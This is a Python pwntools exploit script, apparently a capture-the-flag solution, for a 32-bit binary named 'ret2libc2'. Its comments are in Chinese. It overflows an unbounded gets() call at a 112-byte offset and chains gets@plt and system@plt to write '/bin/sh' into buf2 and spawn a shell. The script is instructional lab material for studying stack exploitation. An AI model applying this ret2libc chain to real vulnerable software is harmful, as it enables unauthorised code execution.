#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc2 
========================
目标: ./ret2libc2   (32 位 ELF, 开启 NX, 无 Canary, 无 PIE)

----
    python3 ret2libc2_exp.py
    python3 ret2libc2_exp.py --cmd "id"
"""
import argparse
import sys

from pwn import ELF, context, p32, process

from exp_common import finish, layout, measure_offset, show_checksec, step

context.log_level = "warn"

BIN = "./ret2libc2"
EXPECT_OFFSET = 112


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2libc2 exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> NX 开启: 不能执行栈上 shellcode")
    print("-> 无 PIE: PLT 和 buf2 的地址固定")

    step(2, "定位漏洞并实测偏移")
    print("main 里 gets(&buf) 没有长度限制:")
    print("  0x080486b3  lea  eax, [esp+0x1c]   ; buf")
    print("  0x080486ba  call gets@plt           ; 漏洞点")
    off = measure_offset(BIN) or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2

    step(3, "收集利用要素: 缺少 \"/bin/sh\", 用 gets 自己写")
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    buf2 = elf.symbols["buf2"]
    print(f"gets@plt   = {gets_plt:#x}")
    print(f"system@plt = {system_plt:#x}")
    print(f"buf2       = {buf2:#x}  (可写, gets 能写进去, system 能读出来)")
    try:
        next(elf.search(b"/bin/sh"))
        print("! 二进制里居然有 /bin/sh, 应检查题目")
    except StopIteration:
        print("-> 二进制里没有 \"/bin/sh\", 所以先用 gets 把它写到 buf2")

    step(4, "构造 payload")
    payload = b"A" * off
    payload += p32(gets_plt) + p32(system_plt) + p32(buf2) + p32(buf2)
    layout(payload, off, [
        (0, off, "填充"),
        (off, 4, f"返回地址 = gets@plt = {gets_plt:#x}"),
        (off + 4, 4, f"gets 的返回地址 = system@plt = {system_plt:#x} (顺带弹掉参数)"),
        (off + 8, 4, f"gets 的参数 = buf2 = {buf2:#x}"),
        (off + 12, 4, f"system 的参数 = buf2 (gets 写完后里面是 \"/bin/sh\")"),
    ])

    step(5, "发送并验证")
    p = process(BIN)
    p.sendline(payload)
    p.sendline(b"/bin/sh")            # 第一次 gets 读入 "/bin/sh" -> buf2
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
